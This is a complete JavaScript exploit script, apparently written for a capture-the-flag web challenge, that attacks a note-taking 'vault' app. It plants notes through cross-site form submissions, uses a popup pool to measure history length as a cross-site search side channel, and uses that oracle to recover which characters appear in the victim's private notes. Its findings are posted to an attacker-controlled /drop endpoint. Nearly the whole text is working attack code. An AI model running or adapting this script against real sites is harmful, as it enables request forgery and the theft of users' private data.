(async () => {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const rtok = () => { try { if (window.__RES__) return window.__RES__; const el = document.getElementById('team'); return el ? el.value : ''; } catch (e) { return ''; } };
  const drop = async (tok, body, method) => {
    const opt = method === 'POST' ? { method: 'POST', body: body == null ? '' : body } : { cache: 'no-store' };
    const r = await fetch('/drop?t=' + encodeURIComponent(tok), opt);
    return await r.text();
  };
  const openPopup = () => window.open('about:blank', '_blank', 'width=320,height=240');
  const T0 = Date.now();
  const now = () => Math.round((Date.now() - T0) / 100) / 10;
  const HIST = [];
  async function log(k, v) {
    try {
      HIST.push({ t: now(), k, v });
      while (JSON.stringify(HIST).length > 3600) HIST.shift();
      await drop(rtok(), JSON.stringify(HIST), 'POST');
    } catch (e) {}
  }
  const vault = window.__VAULT__ || 'http://vault:3000';
  const NAV = 260, BACK = 110, SETTLE = 50;

  // ---- popup pool ----
  const pops = [];
  async function ensurePool(n) {
    while (pops.filter((p) => p && !p.closed).length < n) {
      const w = openPopup();
      if (!w) break;
      pops.push(w);
      await sleep(40);
    }
    return pops.filter((p) => p && !p.closed).length;
  }
  let rr = 0;
  function nextPop() {
    const lp = pops.filter((p) => p && !p.closed);
    if (!lp.length) return null;
    return lp[(rr++) % lp.length];
  }
  async function histLen(w) {
    for (let i = 0; i < 5; i++) {
      try { return w.history.length; } catch (e) {
        try { w.location = 'about:blank'; } catch (e2) {}
        await sleep(180);
      }
    }
    return -1;
  }
  async function measureWith(w, q, pad) {
    if (!w) return -1;
    const url = vault + '/?query=' + encodeURIComponent(q) + '&pad=' + 'P'.repeat(pad) + '&r=' + Math.random().toString(36).slice(2, 8).padEnd(6, 'x');
    try { w.location = 'about:blank'; } catch (e) {}
    await sleep(SETTLE);
    const h0 = await histLen(w);
    if (h0 < 0) return -1;
    try { w.location.replace(url); } catch (e) { w.location = url; }
    await sleep(NAV);
    w.location = url; await sleep(NAV);
    w.location = 'about:blank'; await sleep(BACK);
    const h = await histLen(w);
    if (h < 0) return -1;
    return h - h0;
  }
  async function measure(q, pad) { return await measureWith(nextPop(), q, pad); }
  async function inject(note) {
    const w = nextPop();
    if (!w) return false;
    w.location = 'about:blank'; await sleep(40);
    const d = w.document;
    d.open();
    d.write('<!doctype html><form method="POST" action="' + vault + '/new"><input name="note" value="' + note.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></form>');
    d.close();
    d.forms[0].submit();
    await sleep(300);
    try { w.location = 'about:blank'; } catch (e) {}
    return true;
  }

  try {
    for (let i = 0; i < 60; i++) { if (document.getElementById('team')) break; await sleep(50); }
    await log('start', { res: rtok(), ua: navigator.userAgent });
    const n = await ensurePool(8);
    await log('pool', n);
    if (!n) return;

    // calibration notes: Q1 (3-hex at 4095) and Q2 (4-hex at 4096)
    const Q1 = '^'.repeat(6), Q2 = '`'.repeat(6);
    const put = async (Q, total) => {
      const l1 = Math.floor(total / 3), l2 = Math.floor(total / 3), l3 = total - l1 - l2;
      for (const l of [l1, l2, l3]) await inject(Q + '*'.repeat(l - Q.length));
    };
    await put(Q1, 2284);
    await put(Q2, 2285);

    // charset wide notes (exclude ^ ` * and controls)
    const SCAN = [];
    for (let c = 32; c < 127; c++) { const ch = String.fromCharCode(c); if (ch !== '^' && ch !== '`' && ch !== '*') SCAN.push(ch); }
    const wide = SCAN.join('').repeat(3).slice(0, 761);
    for (let i = 0; i < 3; i++) await inject(wide);
    await log('inj_done', now());

    // calibrate
    let lo = 15200, hi = 16200, found = null;
    for (let i = 0; i < 20 && hi - lo > 1; i++) {
      const mid = (lo + hi) >> 1;
      let d1 = await measure(Q1, mid), d2 = await measure(Q2, mid);
      if (d1 < 0 || d2 < 0) { d1 = await measure(Q1, mid); d2 = await measure(Q2, mid); }
      await log('cs', { mid, d1, d2 });
      if (d1 < 0 || d2 < 0) { hi = mid; continue; }
      if (d1 === 2) hi = mid;
      else if (d2 === 3) lo = mid;
      else if (d1 === 3 && d2 === 2) { found = mid; break; }
      else hi = mid;
    }
    const L = found != null ? found : lo;
    await log('cal', L);

    // charset scan
    const present = [];
    let idx = 0;
    const workers = pops.filter((p) => p && !p.closed);
    const results = new Array(SCAN.length).fill(null);
    await Promise.all(workers.map(async (w0) => {
      let w = w0;
      while (true) {
        const i = idx++;
        if (i >= SCAN.length) break;
        results[i] = await measureWith(w, SCAN[i], L);
      }
    }));
    for (let i = 0; i < SCAN.length; i++) if (results[i] === 2) present.push(SCAN[i]);
    await log('charset', present.join(''));
    await log('raw', results.map((x) => x === 2 ? '2' : x === 3 ? '3' : '.').join(''));
  } catch (e) {
    await log('fatal', String(e && e.stack || e));
  } finally {
    try { for (const w of pops) { try { w.close(); } catch (e2) {} } } catch (e3) {}
  }
})()
